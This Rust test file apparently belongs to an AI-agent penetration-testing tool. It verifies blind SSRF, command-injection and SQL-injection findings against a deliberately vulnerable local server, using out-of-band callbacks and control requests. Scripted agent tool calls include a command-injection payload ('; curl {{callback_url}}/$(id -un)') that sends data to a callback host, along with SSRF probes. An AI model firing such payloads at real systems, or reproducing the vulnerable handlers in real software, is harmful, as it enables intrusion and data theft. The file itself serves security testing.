//! Blind vulnerabilities from request to confirmed finding, with a target that
//! really contacts the callback server.

use super::*;
use crate::callbacks::CallbackServer;
use axum::Router;
use axum::extract::{Query, State};
use axum::routing::{any, get};
use std::sync::atomic::{AtomicBool, Ordering};
use tokio::io::{AsyncReadExt, AsyncWriteExt};

type Params = Query<std::collections::HashMap<String, String>>;

/// Requests a URL as a server would.
async fn fetch(url: String) {
    let Ok(u) = url::Url::parse(url.trim()) else {
        return;
    };
    let at = format!("{}:{}", u.host_str().unwrap(), u.port().unwrap_or(80));
    if let Ok(mut s) = tokio::net::TcpStream::connect(at).await {
        let text = format!(
            "GET {} HTTP/1.1\r\nHost: x\r\nUser-Agent: target\r\n\r\n",
            u.path()
        );
        let _ = s.write_all(text.as_bytes()).await;
        let _ = s.read_to_end(&mut Vec::new()).await;
    }
}

/// `/fetch` requests `url`, `/late` does so afterwards, `/run` runs what
/// follows a `;` in its body, `/any` requests any URL in any parameter. None
/// says so in its answer. Nothing works once `fixed` is set.
async fn target() -> (String, Arc<AtomicBool>) {
    let fixed = Arc::new(AtomicBool::new(false));
    let app = Router::new()
        .route(
            "/fetch",
            get(|State(f): State<Arc<AtomicBool>>, q: Params| async move {
                if let Some(u) = q.get("url").filter(|_| !f.load(Ordering::SeqCst)) {
                    fetch(u.clone()).await;
                }
                "ok"
            }),
        )
        .route(
            "/late",
            get(|q: Params| async move {
                if let Some(u) = q.get("url").cloned() {
                    tokio::spawn(async move {
                        tokio::time::sleep(Duration::from_millis(2600)).await;
                        fetch(u).await;
                    });
                }
                "ok"
            }),
        )
        .route(
            "/run",
            any(|body: String| async move {
                if let Some((_, command)) = body.split_once("; curl ") {
                    fetch(command.replace("$(id -un)", "www-data")).await;
                }
                "ok"
            }),
        )
        .route(
            "/any",
            get(|q: Params| async move {
                for v in q.values() {
                    fetch(v.clone()).await;
                }
                "ok"
            }),
        )
        .route(
            "/sql",
            get(|q: Params| async move {
                fetch(q["ref"].clone()).await;
                match q["id"].contains('\'') {
                    true => "You have an error in your SQL syntax",
                    false => "a lamp",
                }
            }),
        )
        .with_state(fixed.clone());
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}", listener.local_addr().unwrap());
    tokio::spawn(async move { axum::serve(listener, app).await.unwrap() });
    (url, fixed)
}

/// Reached as `localhost`, which the scope (127.0.0.1) does not cover.
async fn callbacks() -> Arc<CallbackServer> {
    let tcp = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = tcp.local_addr().unwrap().port();
    CallbackServer::on(tcp, &format!("http://localhost:{port}/oob"), None).unwrap()
}

fn plan() -> Vec<Reply> {
    vec![
        reply(tool_use(
            "p1",
            "dispatch_intent",
            json!({ "from_node": 0, "title": "Blind", "rationale": "", "host": "127.0.0.1" }),
        )),
        reply(end_turn("p2", "ok")),
        reply(tool_use("p3", "prove_goal", json!({ "summary": "done" }))),
    ]
}

/// Runs one worker, and returns what the worker and the planner were sent.
async fn work(
    replies: Vec<Reply>,
    change: impl FnOnce(&mut Setup),
) -> (Arc<Run>, Vec<Value>, Vec<Value>) {
    let mock = MockHttpClient::new();
    script(&mock, plan(), replies);
    let mut setup = Setup::new(mock.client());
    setup.callbacks = Some(callbacks().await);
    change(&mut setup);
    let run = make_run(setup);
    crate::engine::execute(run.clone()).await.unwrap();
    assert_eq!(mock.remaining(), 0);
    (
        run,
        requests_of(&mock, "You are a worker"),
        requests_of(&mock, "You are the planner"),
    )
}

fn http(id: &str, url: String) -> Reply {
    reply(tool_use(
        id,
        "http_request",
        json!({ "method": "GET", "url": url }),
    ))
}

fn finding(id: &str, class: &str, proof: &str, quote: &str, control: &str) -> Reply {
    reply(tool_use(
        id,
        "record_finding",
        json!({
            "title": format!("Blind {class}"), "severity": "high", "vuln_type": class,
            "host": "127.0.0.1", "description": "d", "reproduction": "r",
            "request_ids": [proof], "quotes": [quote], "control_request_id": control
        }),
    ))
}

fn last(asked: &[Value], n: usize) -> String {
    asked[n]["messages"]
        .as_array()
        .unwrap()
        .last()
        .unwrap()
        .to_string()
}

fn why_not(run: &Run) -> String {
    match &run.findings.lock().unwrap()[0].verification {
        Verification::Unverified(why) => why.clone(),
        v => panic!("{v:?}"),
    }
}

#[tokio::test]
async fn blind_ssrf_is_confirmed_by_a_second_callback() {
    let (url, _) = target().await;
    let (run, asked, _) = work(
        vec![
            http("w1", format!("{url}/fetch?url={{{{callback_url}}}}")),
            http("w2", format!("{url}/fetch?note=%7B%7Bcallback_url%7D%7D")),
            finding("w3", "ssrf", "r2", "HTTP callback", "r3"),
            finish_worker("w4"),
        ],
        |_| (),
    )
    .await;
    let told = last(&asked, 1);
    assert!(told.contains("CALLBACK RECEIVED"), "{told}");
    assert!(told.contains("User-Agent: target"), "{told}");
    assert!(last(&asked, 2).contains("no callback to http://localhost"));
    assert!(last(&asked, 3).contains("CONFIRMED"), "{}", last(&asked, 3));

    let all = run.ledger.all();
    let methods: Vec<&str> = all.iter().map(|e| e.method.as_str()).collect();
    assert_eq!(
        methods,
        ["GET", "CALLBACK", "GET", "GET", "CALLBACK", "GET"],
        "planted, came, control, planted again, came again, control again"
    );
    let token = |n: usize| all[n].callback.as_ref().unwrap().token.clone();
    assert_eq!(token(0), token(1));
    assert_ne!(token(0), token(3), "a repeat has an address of its own");
    assert!(all[3].url.contains(&token(3)) && !all[3].url.contains(&token(0)));
    assert!(!all[1].response_body.contains(&token(0)));
    assert_eq!(all[1].received.as_ref().unwrap().request, "r1");
}

/// A user name after the address shows that a command ran. A control with the
/// address as plain text shows that it is not just a URL the server fetches.
#[tokio::test]
async fn blind_command_injection_needs_its_quote_again() {
    let (url, _) = target().await;
    let run_body = |id: &str, body: &str| {
        reply(tool_use(
            id,
            "http_request",
            json!({ "method": "POST", "url": format!("{url}/run"), "body": body }),
        ))
    };
    let (run, asked, _) = work(
        vec![
            run_body("w1", "host=a; curl {{callback_url}}/$(id -un)"),
            run_body("w2", "host=a {{callback_url}}/x"),
            finding("w3", "rce", "r2", "TOKEN/www-data", "r3"),
            finish_worker("w4"),
        ],
        |s| s.writes = WritePolicy::Allow,
    )
    .await;
    assert!(last(&asked, 1).contains("/oob/TOKEN/www-data"));
    assert!(last(&asked, 3).contains("CONFIRMED"), "{}", last(&asked, 3));
    let sent = run.ledger.get("r4").unwrap();
    let token = sent.callback.unwrap().token;
    let body = sent.replay.unwrap().body.unwrap();
    assert!(body.contains(&format!("{token}/$(id -un)")), "{body}");
}

#[tokio::test]
async fn a_control_that_calls_back_or_carries_no_address_is_refused() {
    let (url, _) = target().await;
    let (run, asked, _) = work(
        vec![
            http("w1", format!("{url}/any?url={{{{callback_url}}}}")),
            http("w2", format!("{url}/any?note={{{{callback_url}}}}")),
            http("w3", format!("{url}/any?url=1")),
            finding("w4", "ssrf", "r2", "HTTP callback", "r3"),
            finding("w5", "ssrf", "r2", "HTTP callback", "r5"),
            // The same request again is no control, though its address differs.
            http("w6", format!("{url}/any?url={{{{callback_url}}}}")),
            finding("w7", "ssrf", "r2", "HTTP callback", "r6"),
            finish_worker("w8"),
        ],
        |_| (),
    )
    .await;
    assert!(last(&asked, 4).contains("led to a callback too"));
    assert!(last(&asked, 5).contains("carried no callback address"));
    assert!(last(&asked, 7).contains("same request as the proof"));
    why_not(&run);
    assert_eq!(run.ledger.len(), 7, "nothing was sent again");
}

/// Requests that happen to carry an address are judged by their responses.
#[tokio::test]
async fn a_finding_in_the_response_is_not_confused_by_a_callback() {
    let (url, _) = target().await;
    let (_, asked, _) = work(
        vec![
            http("w1", format!("{url}/sql?id='&ref={{{{callback_url}}}}")),
            http("w2", format!("{url}/sql?id=1&ref={{{{callback_url}}}}")),
            finding("w3", "sqli", "r1", "error in your SQL syntax", "r3"),
            finish_worker("w4"),
        ],
        |_| (),
    )
    .await;
    assert!(last(&asked, 3).contains("CONFIRMED"), "{}", last(&asked, 3));
}

/// Payloads that fire after the worker has gone reach the planner.
#[tokio::test]
async fn a_late_callback_is_waited_for_or_told_to_the_planner() {
    let (url, _) = target().await;
    let late = format!("{url}/late?url={{{{callback_url}}}}");
    let check = |id: &str, request: &str, secs: u64| {
        reply(tool_use(
            id,
            "check_callbacks",
            json!({ "request_id": request, "wait_seconds": secs }),
        ))
    };
    let (_, asked, _) = work(
        vec![
            http("w1", late.clone()),
            check("w2", "r1", 10),
            check("w3", "r9", 1),
            finish_worker("w4"),
        ],
        |_| (),
    )
    .await;
    assert!(last(&asked, 1).contains("no callback to"));
    assert!(last(&asked, 2).contains("CALLBACK RECEIVED"));
    assert!(last(&asked, 3).contains("does not exist"));

    let mock = MockHttpClient::new();
    let mut setup = Setup::new(mock.client());
    setup.callbacks = Some(callbacks().await);
    let run = make_run(setup);
    let c = run.callbacks.as_ref().unwrap();
    let address = c.address();
    let mut ex = run
        .net
        .send(
            &crate::net::HttpCall {
                method: "GET".into(),
                url: address.fill(&late).unwrap(),
                headers: vec![],
                body: None,
                redact: vec![],
            },
            Some(1),
        )
        .await
        .unwrap();
    ex.callback = Some(address);
    ex.id = run.ledger.record(ex.clone());
    c.plant(&ex);
    tokio::time::sleep(Duration::from_millis(3000)).await;
    let ask = |running| c.news(&run.ledger, &run.identities, |_| running);
    assert!(ask(true).is_empty(), "its worker is still there to look");
    let told = ask(false);
    assert_eq!(told.len(), 1);
    let line = crate::callbacks::line(&told[0]);
    assert!(
        line.starts_with("r2: HTTP callback for request r1"),
        "{line}"
    );
    assert!(ask(false).is_empty(), "told once");
}

#[tokio::test]
async fn without_a_server_or_with_it_in_scope_nothing_is_sent() {
    let (url, _) = target().await;
    let ask = format!("{url}/fetch?url={{{{callback_url}}}}");
    let (run, asked, _) = work(vec![http("w1", ask.clone()), finish_worker("w2")], |s| {
        s.callbacks = None
    })
    .await;
    assert!(last(&asked, 1).contains("no callback server"));
    assert!(run.ledger.is_empty());
    assert!(!asked[0].to_string().contains("check_callbacks"));

    let tcp = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let base = format!("http://{}", tcp.local_addr().unwrap());
    let in_scope = CallbackServer::on(tcp, &base, None).unwrap();
    let (run, _, _) = work(vec![http("w1", ask.clone()), finish_worker("w2")], |s| {
        s.callbacks = Some(in_scope)
    })
    .await;
    assert!(run.callbacks.is_none() && run.ledger.is_empty());

    let race = json!({ "method": "GET", "url": ask, "copies": 2 });
    let (run, asked, _) = work(
        vec![
            reply(tool_use("w1", "race_requests", race)),
            finish_worker("w2"),
        ],
        |_| (),
    )
    .await;
    assert!(last(&asked, 1).contains("only http_request can carry"));
    assert!(run.ledger.is_empty());
}

/// Retested later by another process: a callback is still a proof, and none is
/// not a fix, since the server may just be out of reach.
#[tokio::test]
async fn a_retest_plants_a_new_address() {
    let (url, fixed) = target().await;
    let dir = super::resume::fresh_dir("callback-retest");
    let mock = MockHttpClient::new();
    script(
        &mock,
        plan(),
        vec![
            http("w1", format!("{url}/fetch?url={{{{callback_url}}}}")),
            http("w2", format!("{url}/fetch?note={{{{callback_url}}}}")),
            finding("w3", "ssrf", "r2", "HTTP callback", "r3"),
            finish_worker("w4"),
        ],
    );
    let mut params = super::resume::params("callback-retest", &dir, WritePolicy::Deny);
    params.callbacks = Some(callbacks().await);
    let run = crate::setup::build_run(
        params,
        super::resume::llm(&mock),
        None,
        super::resume::dry(),
        crate::events::Events::none(),
    )
    .await
    .unwrap();
    crate::engine::execute(run.clone()).await.unwrap();
    crate::engine::write_artifacts(&run).await.unwrap();
    assert_eq!(
        run.findings.lock().unwrap()[0].verification,
        Verification::Verified
    );
    drop(run);

    use david_core::proof::Verdict;
    let check = async |server: Option<Arc<CallbackServer>>| {
        let done = crate::retest::retest(crate::retest::Request {
            dir: dir.clone(),
            findings: vec![],
            by: "tester".into(),
            race_values: vec![],
            identities: Default::default(),
            judah: super::resume::dry(),
            sandbox: None,
            callbacks: server,
        })
        .await
        .unwrap();
        (done[0].1.verdict, done[0].1.reason.clone())
    };
    let (v, why) = check(Some(callbacks().await)).await;
    assert_eq!(v, Verdict::Reproduced, "{why}");
    let (v, why) = check(None).await;
    assert_eq!(v, Verdict::Inconclusive);
    assert!(why.contains("needs the callback server"), "{why}");
    fixed.store(true, Ordering::SeqCst);
    let (v, why) = check(Some(callbacks().await)).await;
    assert_eq!(v, Verdict::Inconclusive);
    assert!(why.contains("no callback came"), "{why}");
    std::fs::remove_dir_all(dir).unwrap();
}

/// After a restart, addresses given out before still count.
#[tokio::test]
async fn a_resumed_run_still_knows_its_addresses() {
    let (url, _) = target().await;
    let (run, _, _) = work(
        vec![
            http("w1", format!("{url}/fetch?url={{{{callback_url}}}}")),
            http("w2", format!("{url}/fetch?note={{{{callback_url}}}}")),
            finish_worker("w3"),
        ],
        |_| (),
    )
    .await;
    let ledger = TrafficLedger::from_exchanges(run.ledger.all());
    let tcp = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let base = format!("http://localhost:{}/oob", tcp.local_addr().unwrap().port());
    let server = CallbackServer::on(tcp, &base, None).unwrap();
    let again = crate::callbacks::Callbacks::new(Some(&server), &run.scope, &ledger).unwrap();
    let quiet = ledger.get("r3").unwrap().callback.unwrap().token;
    fetch(format!("{base}/{quiet}")).await;
    fetch(format!("{base}/{}", "a".repeat(20))).await;
    let told = again.news(&ledger, &run.identities, |_| false);
    assert_eq!(told.len(), 1);
    assert_eq!(told[0].received.as_ref().unwrap().request, "r3");
    assert_eq!(told[0].id, "r4");
}
